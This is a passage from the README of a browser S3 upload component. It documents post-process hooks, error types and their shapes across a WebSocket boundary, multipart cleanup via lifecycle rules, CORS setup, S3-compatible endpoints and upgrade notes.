| `error` | populated with `{ name, message }` of the thrown error; `s3-uploader:error` dispatched (once, on a remote Shell too) |
| `url` | **not** published (no presigned GET minted) |
| the `complete` / `completeMultipart` RPC | rejects with the same error |

The upload is over then: `complete()` cannot be called again for it. To recover,
upload again, or let a server-side job pick up the retained object. A hook that
passed before the failing one is not rolled back — and neither are the hooks
when signing the download URL fails after all of them have passed.

Hooks run **sequentially** — the first **fatal** hook to throw aborts the
rest. The Core deliberately does **not** auto-delete the S3 object on hook
failure, because that decision depends on your invariants (DB insert rolled
back? virus scan quarantined? audit trail needed?). If you want rollback,
call `core.deleteObject(key)` from an outer try/catch around the hook you
register.

### What hooks are told

```ts
{ bucket, key, objectKey, etag?, size?, contentType? }
```

`size`, `contentType` and the `etag` of a single PUT are what the **browser**
reported. Nothing has looked at S3: a client that sends the messages without the
upload gets a hook call for an object that does not exist. Where that matters,
let the Core check first:

```ts
const core = new S3Core(provider, undefined, { verifyObject: true });
```

It then reads the stored object (one HEAD request, `s3:GetObject`), rejects the
upload if it is missing or its size is not the declared one, and hands the hooks
the real values. Like after any other post-process failure, the object is
retained. A custom provider needs `headObject()` for this.

### When the upload is cancelled while hooks run

Once the browser has reported the last byte, the object is in the bucket, and
the hooks run to the end — also when the user calls `abort()` or the connection
drops in the meantime. The browser sees a cancelled or failed upload, your
database has the asset, and the user will probably try again. **Write hooks so
that running them twice for the same `objectKey` is harmless** (an upsert, not
an insert).

There is no time limit on a hook. The user can `abort()` the wait, not the hook.

### Fatal vs non-fatal hooks

By default every hook is **fatal**: a throw aborts the chain and rejects the
upload. That is the right behavior for hooks that gate the upload (DB insert,
virus scan, content-type allowlist) — losing them is unsafe.

For ancillary hooks whose failure must **not** invalidate the upload (audit
log, notification, metrics), opt out with `{ fatal: false }`:

```ts
core.registerPostProcess(logAudit,  { fatal: false }); // warn, keep going
core.registerPostProcess(virusScan);                   // gate (fatal default)
core.registerPostProcess(insertDB);                    // gate (fatal default)
```

A non-fatal throw is surfaced via a `s3-uploader:postprocess-warning` event on
the Core's target (detail: `{ error, ctx }`) and the chain continues with
the next hook. This removes the implicit "wrap your own try/catch" tax that
ancillary hooks would otherwise carry, and prevents a logging sink outage
from blocking real uploads.

**Atomicity with your DB.** There is no two-phase commit between S3 and your
database. The supported patterns are:

1. *Write-then-DB* — let the upload land in S3, insert into the DB from the
   post-process hook. If the DB insert fails, the object is orphaned; a
   periodic reconciliation job (list S3, left-anti-join DB) cleans it up.
2. *Shadow-prefix-then-move* — upload to `staging/...`, insert into DB from
   the hook, then rename (server-side copy + delete) into `canonical/...`.
   More work, but the DB is the sole source of truth at rest.

## ETag and integrity

- **Single PUT** — the ETag is the MD5 of the object content. Safe to use as
  an integrity check if you read it from S3 (`verifyObject`); the browser
  reports it otherwise.
- **Multipart** — S3's multipart ETag is **not** an MD5 of the content; it is
  an MD5 of the concatenated part MD5s plus `-<partCount>`. Do not compare it
  against a client-side file hash.
- **x-amz-checksum-sha256** — not currently emitted or validated by
  `AwsS3Provider`. If you need end-to-end SHA-256 verification, compute it
  client-side and store it in your DB via the post-process hook, or wrap
  `IS3Provider` to add the header and verify the response.

## Error types

Errors surfaced through `s3-uploader:error` (and the `error` property) come from
two distinct layers, and the package treats them differently. Where an error
was raised — browser or server — also decides what shape it has when it
reaches a remote `<s3-uploader>`; see
[How errors cross the remote boundary](#how-errors-cross-the-remote-boundary).

### Package-owned errors — discriminated union

Cases the package itself raises are exported as named classes **and** unioned
under a single `S3OwnedError` type, so consumers get exhaustive narrowing
without parsing message strings:

| class | thrown when | retried? |
|---|---|---|
| `PutHttpError` | a browser PUT receives a non-2xx status. Carries `status` and `responseBody`. | yes for 408 / 429 / 5xx; no for other 4xx |
| `MissingEtagError` | a 2xx PUT response has no visible `ETag` header (CORS `ExposeHeaders` or non-emitting S3-compatible server). | no — configuration issue |

```ts
import {
  PutHttpError, MissingEtagError,
  type S3OwnedError,
} from "@csbc-dev/s3-uploader";

function handleOwned(err: S3OwnedError): void {
  switch (err.name) {                         // exhaustive on the union
    case "MissingEtagError":
      // Surface a CORS-fix prompt; never going to self-heal.
      return;
    case "PutHttpError":
      // err.status, err.responseBody available
      if (err.status === 403) { /* likely expired single-PUT presign */ }
      return;
  }
}

s3.addEventListener("s3-uploader:error", (e) => {
  const err = (e as CustomEvent).detail;
  if (err instanceof PutHttpError || err instanceof MissingEtagError) {
    handleOwned(err);
  } else {
    // Upstream / transport — see next section.
  }
});
```

`S3OwnedError` is intentionally **closed**: every member is a class this
package raises itself, so adding a new member is a breaking change you can
catch at compile time. If the union widens in a future release, your
`switch` will surface a non-exhaustive warning at the unhandled case rather
than silently changing behavior at runtime.

### Upstream errors — passed through unwrapped

Errors **not** owned by this package — `AccessDenied`, `NoSuchBucket`,
`InvalidPart`, CORS preflight rejections, the underlying transport's
network errors — are passed through with the upstream `name` and `message`
preserved (an `<s3-uploader>` with an in-process Core exposes the original
`Error` instance; over the remote boundary they arrive as plain objects —
see below). **They are not members of `S3OwnedError`** and are
deliberately not wrapped:

- `AwsS3Provider` already produces messages that discriminate the SDK error
  code (`initiateMultipart failed (403): AccessDenied Access Denied`); wrapping
  each into a class here would couple the package to AWS's evolving error
  vocabulary. S3's full response stays on the server, as `responseBody` on
  `core.originalError`.
- The WebSocket transport and browser XHR layer have their own established
  error shapes that downstream tooling already handles.
- A single "wraps everything" parent class would force consumers to
  re-discriminate by message anyway.

If you need code-level discrimination on upstream cases, do it where the
vocabulary is stable: in your wrapped `IS3Provider`, throw your own errors at
the boundary you control and give each a distinctive **`name`**. The `name`
is what survives the wire: a remote `<s3-uploader>` receives
`{ name, message }`, not your class, so discriminate with
`err.name === "QuotaExceeded"` rather than `instanceof` (the class only
survives with an in-process Core). A provider that rejects with a plain
object or a string is turned into an `Error` with the same `name` /
`message` before it is rethrown.

### How errors cross the remote boundary

| failure | `s3-uploader:error` detail / `el.error` on a remote `<s3-uploader>` | `upload()` rejects with |
|---|---|---|
| inside the Core and published on its `error` — provider rejection, fatal `registerPostProcess` hook, `completeMultipart` failure | plain `{ name, message }`, mirrored from `S3Core.error` (no class, no `stack`, no extra fields) — dispatched **once** | the `Error` that `RemoteCoreProxy` rebuilds from the throw envelope (`name`, `message`, a string `code` when the error had one; a server `stack` only if the server's `RemoteShellProxy` was created with `includeStack: true`) |
| inside the Core but **not** published — argument / state validation (`bucket is required`, `complete() key mismatch`, `… without an active upload`), a request superseded by a newer one | that rebuilt `Error` — dispatched by the Shell, once | the same instance |
| in the browser — `PutHttpError`, `MissingEtagError` | the real `Error` instance, dispatched by the Shell | the same instance |
| in the remote layer, outside any Core command — `WC_BINDABLE_TIMEOUT`, `_SYNC_TIMEOUT`, `_DISPOSED`, `_TERMINAL_FAILURE`, `_INVALID_JSON_VALUE`, `_INVALID_RETURN_VALUE`, `WCB_REMOTE_PENDING_LIMIT`, … | the `Error` from `@wc-bindable/remote`, with its `code` — dispatched by the Shell | the same instance |
| the WebSocket failing to connect or dropping | `Error("[@csbc-dev/s3-uploader] WebSocket connection failed: <url>")` / `… connection lost: <url>`, dispatched by the Shell — once, however much was in flight | what the in-flight operation failed with as a consequence: `WC_BINDABLE_DISPOSED` for a pending Core command, `upload aborted.` for a cancelled PUT. These are **not** dispatched again. |

Every failure produces exactly one `s3-uploader:error` — also under
`trigger = true`, which swallows the `upload()` rejection. A cancelled upload counts as one. The Shell
dispatches a failure itself unless it has already been delivered: by the
Core's `error` mirror while that command was in flight, or by the
WebSocket-failure event for the drop that caused it.

After a lost connection the element stays disconnected until it has something to
do: the next `upload()` (or `trigger = true`) opens a new one. An idle
connection is not kept alive, so a proxy that cuts it after a minute causes one
`connection lost` event and no harm to the next upload.

A call made before the connection's handshake has completed — the
`bucket` / `prefix` / `content-type` sync when the element connects, or an
`upload()` started right after — waits in `RemoteCoreProxy` until the
server's `sync` response has been applied. If the server never answers,
the proxy gives up after 30 s (its `syncTimeoutMs`): each waiting call
rejects with `WC_BINDABLE_SYNC_TIMEOUT`, and every later call with
`WC_BINDABLE_TERMINAL_FAILURE`, until the element is disconnected and
connected again (or the WebSocket closes, which is reported as a
connection failure, as above). This is the exception to the one-event
rule: the Shell dispatches each of those rejections. (Before
`@wc-bindable/remote` 0.11 such an `upload()` waited forever, and each
connect-time sync timed out on its own with `WC_BINDABLE_TIMEOUT`.)

`S3Core.error` itself (what server-side code reads, and the `detail` of the
Core's own `s3-uploader:error`) is always the plain `{ name, message }`
object. `stack` is withheld from it because the browser is an untrusted
boundary.

To log or monitor the original exception on the server, read
**`core.originalError`**. In a remote setup this is the only way to get it:
`RemoteShellProxy` catches the failed command's rejection and answers the
browser itself, so your code never sees that promise.

- It is the provider's or `registerPostProcess` hook's own `Error` instance,
  with its class, `stack`, `cause` and extra fields (an AWS SDK `$metadata`,
  …). A rejection that was not an `Error` is the `Error` the Core rethrew in
  its place, with the same `name` / `message`.
- It changes together with `error`: it is set before the Core dispatches
  `s3-uploader:error`, and it is `null` whenever `error` is. Listen on the
  Core (or on the `target` you constructed it with) and read it there, as in
  the [server Quick Start](#1-server-node).
- It covers the failures the Core publishes on `error`, the first row of the
  table above. Validation rejections that publish nothing (`bucket is
  required`, a key mismatch, a superseded request) do not appear here. They
  are caused by the request itself and reach the browser as the rejection.
- It is **not** declared in `S3Core.wcBindable`. `RemoteShellProxy` reads,
  forwards and accepts only declared names, so this value is never sent in a
  `sync` or an `update` and cannot be invoked or set. The failed command's
  own `throw` reply is unchanged: `RemoteShellProxy` still builds it from
  the rethrown `Error` (the last column of the table). That envelope
  carries `name`, `message` and a string `code`; it adds `stack` and a
  JSON-safe `cause` only when the server creates `RemoteShellProxy` with
  `includeStack` / `includeCause`, which `@wc-bindable/remote` leaves off
  by default since 0.11 — keep them off for browser clients.

When you call Core commands directly (no remote layer), the rejected promise
carries the same instance.

> **Breaking change (`@wc-bindable/remote` 0.10 upgrade).** `S3Core.error` and
> the `detail` of the Core's own `s3-uploader:error` used to be the thrown
> `Error` instance (with a `toJSON` patch for the wire); they are now always
> the plain `{ name, message }` object, and a provider / hook rejection that
> is not an `Error` is rethrown as an `Error` with the same `name` /
> `message`. Server code that checks `core.error instanceof Error` or reads
> `core.error.stack` must change: read `core.originalError` for the
> instance. A browser-side `<s3-uploader>` is
> unaffected in shape: a remote one always received plain objects for
> Core-side failures (now without `stack`), and one with an in-process Core
> still exposes the original instance.

## Resumability

This component is **not resumable**. When the WebSocket drops mid-multipart,
`ws.on("close", () => core.abort())` tells S3 to abort the multipart upload —
which frees storage but means there is no partial state to resume from.
A subsequent upload opens a new connection and re-uploads every byte.

For workloads with single-file uploads in the low-GB range this is usually
acceptable. For workloads that routinely ship tens of GB over flaky links
you want a resumable design (persist `uploadId` + completed part list across
reconnects, reuse them on the next session).

**Roadmap.** Resumable mode is **not** planned for the core package — the
required machinery (durable `uploadId` + part-etag store, reconnect
handshake, server-side Core re-attach across WebSocket sessions) materially
expands the surface area and is out of scope for the "control-plane only"
design. The intended path is a separate `@csbc-dev/s3-uploader-resumable`
companion that composes with this package via `IS3Provider` +
`registerPostProcess` (the same seams documented above). PRs that build it
in-tree as a sibling package are welcome; until then, treat in-flight
multiparts as discardable on disconnect.

### Residual orphan-parts risk

The `ws.on("close", () => core.abort())` hook and the provider-failure path
in `completeMultipart` both call `abortMultipart` as **best-effort** cleanup
(fire-and-forget with a swallowed catch — we intentionally do not block the
caller on cleanup, and the server may itself be unreachable at that point).
If that abort also fails (control plane outage, process crashes mid-call,
etc.), S3 keeps the uploaded parts and keeps billing for them.

The standard mitigation is a bucket-level lifecycle rule that sweeps them
automatically:

```json
{
  "Rules": [{
    "ID": "abort-orphan-multipart",
    "Status": "Enabled",
    "Filter": {},
    "AbortIncompleteMultipartUpload": { "DaysAfterInitiation": 1 }
  }]
}
```

Set the window to match your longest legitimate multipart (seconds to hours,
not days). Most S3-compatible stores (R2, MinIO, Wasabi, etc.) expose the
same `AbortIncompleteMultipartUpload` action on their lifecycle APIs, but
support level and exact parameter names vary — **check your provider's
current lifecycle documentation** before relying on it. If the action is
not available on your store, you will need an out-of-band sweeper
(`ListMultipartUploads` → `AbortMultipartUpload` on anything older than the
chosen window).

Configuring a backstop on every bucket that hosts `<s3-uploader>` uploads is
strongly recommended — it is the operational safety net that covers the
"best-effort cleanup itself failed" residual case.

## Scaling characteristics

A useful side effect of the "bytes never traverse the WebSocket" design is
that the **server cost is decoupled from upload size**:

- Per upload, the server holds: one WebSocket slot, one `S3Core` instance,
  and any per-hook state (DB connections, scan queue tickets).
- It does **not** hold the bytes. The browser PUTs directly to S3; the
  server only signs URLs, receives progress reports, runs the post-process
  hook, and presigns the final GET.

In big-O terms the server-side work is `O(connections × signing_rate)`,
not `O(bytes_uploaded)`. A 100 GB upload costs the server a signature per part
(at most 10 000) and the progress reports, spread over the upload's wall-clock
time; a 1 KB upload costs a handful of small RPCs. The bandwidth and storage cost lives entirely
on AWS's side of the wire.

This makes the package a good fit for workloads that would otherwise force
horizontal scaling on the upload-receiver tier: large media ingest, dataset
uploads, regulatory archives. Plan capacity by concurrent **connections**
(≈ a few KB of process memory each + your hook's per-call cost), not by
expected throughput. The constraints that *do* scale with byte volume —
S3 request rate, lifecycle / replication, downstream processing — sit on
AWS or in your own post-process pipeline, not in this Core.

## S3 bucket CORS

Browser-side PUTs hit `https://<bucket>.s3.<region>.amazonaws.com` directly, so the bucket needs:

```json
[
  {
    "AllowedOrigins": ["https://your-app.example.com"],
    "AllowedMethods": ["PUT", "GET"],
    "AllowedHeaders": ["*"],
    "ExposeHeaders": ["ETag"]
  }
]
```

`ExposeHeaders: ["ETag"]` is required — both the single-PUT and multipart paths read each PUT's `ETag` header and forward it to the server. (Initiate / Complete / Abort happen server-side and do **not** need browser CORS.)

A 2xx PUT whose response has no visible `ETag` is treated as a hard failure
(`MissingEtagError`) and is **not** retried — the two realistic causes
(missing `ExposeHeaders` on CORS, or an S3-compatible server that does not
emit ETag) are both configuration issues that retrying cannot fix. This
applies uniformly to both the single PUT path (failing before `complete()`)
and the per-part PUT path (failing before `completeMultipart()`), so
`<s3-uploader>` never completes an upload without an etag. A single PUT that
fails this way has stored its object all the same.

## S3-compatible stores

`AwsS3Provider` accepts `endpoint` and `forcePathStyle` for R2, MinIO, Wasabi, etc.:

```ts
new AwsS3Provider({
  endpoint: "https://<accountid>.r2.cloudflarestorage.com",
  forcePathStyle: true,  // required for MinIO; optional for R2
});
```

Bucket names may contain letters, digits, `.`, `_` and `-`; anything else is
refused before signing, because the name becomes part of the URL — in
virtual-hosted style, of its host.

**Endpoint path prefix.** Reverse-proxy deployments can mount the store under
a non-root path — the provider preserves any pathname on `endpoint` and
signs the full URL:

```ts
new AwsS3Provider({
  endpoint: "https://example.com/storage", // → https://example.com/storage/<bucket>/<key>
  forcePathStyle: true,
});
```

The path prefix is covered by the SigV4 signature, so the reverse proxy must
forward the request without rewriting the path. If your proxy strips the
prefix before handing the request to S3, sign against the bare-origin
endpoint instead.

## Configuration lifecycle

`bootstrapS3()` (or equivalent `setConfig(...)` before auto-registration) is
intended to be called **once**, **before any `<s3-uploader>` element is
connected** to the document. The registered tag names, the `enableRemote`
flag, and the remote-core URL are all read at element-connect time and the
element caches its own view of the mode it initialised under.

Calling `setConfig` / `bootstrapS3` again after elements have been
connected is **undefined behaviour**: the existing elements keep their
cached mode (including whether they have a local `S3Core` or a remote
proxy), but newly connected elements see the new settings. This inconsistent
split is rarely what callers want.

- `deleteObject` during an active upload on the **same key** is the
  caller's responsibility. Core emits a
  `s3-uploader:delete-during-upload-warning` event when it detects the
  collision, but it does not auto-abort the upload or fail the delete —
  both are legitimate protocols. If your flow cannot tolerate the race,
  call `abort()` on the `<s3-uploader>` element first (or wait for
  `completed`) before issuing the delete.

## Package entry points

| subpath | environment | exports |
|---|---|---|
| `@csbc-dev/s3-uploader` | browser | `bootstrapS3`, `WcsS3`, `WcsS3Callback`, `S3Core`, `AwsS3Provider`, retry helpers, types |
| `@csbc-dev/s3-uploader/server` | Node | `S3Core`, `AwsS3Provider`, `presignS3Url`, retry helpers, types — **no `HTMLElement`-based code** |
| `@csbc-dev/s3-uploader/auto` | browser (side-effect) | calls `bootstrapS3()` so `<s3-uploader>` and `<s3-callback>` are registered on import. Does not enable the connection to a server: call `setConfig({ remote: { enableRemote: true, remoteCoreUrl } })` before an element is connected, or `upload()` fails with `no core attached` |
| `@csbc-dev/s3-uploader/auto/remoteEnv` | browser (side-effect) | calls `bootstrapS3({ remote: { enableRemote: true, remoteSettingType: "env" } })` — reads the WS URL from `globalThis.S3_REMOTE_CORE_URL` or `process.env.S3_REMOTE_CORE_URL` |

The default barrel is browser-targeted on purpose. Importing it from Node
fails at module evaluation (`HTMLElement is not defined`); use `/server`
for any code that runs outside a browser.

## Upgrading from 0.3

Upgrade the server and the browser together.

- **The browser can no longer set `bucket` / `prefix`, nor call
  `requestDownload` / `deleteObject`.** Set the first two on the Core. If your
  pages rely on them, see [What the browser may reach](#what-the-browser-may-reach).
  A subclass that overrides the setters to ignore the client keeps working and
  is no longer needed.
- **The declared `Content-Type` is signed.** A custom client has to send the
  `headers` it is given, unchanged.
- **`requestMultipartUpload` returns at most 100 signed parts**, and
  `partCount`. An `<s3-uploader>` of 0.3 against this server fails for larger
  files with `expected N parts`.
- **`abort()` rejects `upload()` at once**, also while hooks run. That case used
  to resolve with `""`; on the Core, `complete()` / `completeMultipart()` and an
  overtaken `requestUpload()` reject with `… superseded` too.
- **`trigger = true` / `upload()` in a `completed` or `error` listener starts an
  upload.** It used to be ignored.
- **`upload()` reconnects after a lost connection** instead of failing with
  `no core attached`.
- Keys with a `.` or `..` segment and bucket names with other characters than
  letters, digits, `.`, `_`, `-` are refused before signing.
- S3's response body is no longer part of error messages.

## End-to-end examples

Runnable demos live under [examples/](examples/): one shared WebSocket server
(`S3Core` + `RemoteShellProxy`, server-side credentials, prefix scoping, a
post-process hook) backing four upload clients — the same surface built four
ways:

| Client | Stack | Binding style |
|---|---|---|
| [examples/vanilla/](examples/vanilla/) | Vite + `bind()` | imperative |
| [examples/react/](examples/react/) | Vite + React 19 + `@wc-bindable/react` | `useWcBindable` (callback ref + fan-out) |
| [examples/vue/](examples/vue/) | Vite + Vue 3 + `@wc-bindable/vue` | `useWcBindable` composable |
| [examples/wcstack-state/](examples/wcstack-state/) | CDN `<wcs-state>` + `data-wcs` | declarative HTML |

Start [examples/server/](examples/server/) first, then any client — see the
[examples README](examples/README.md) for the full run order and port table.

## License

MIT
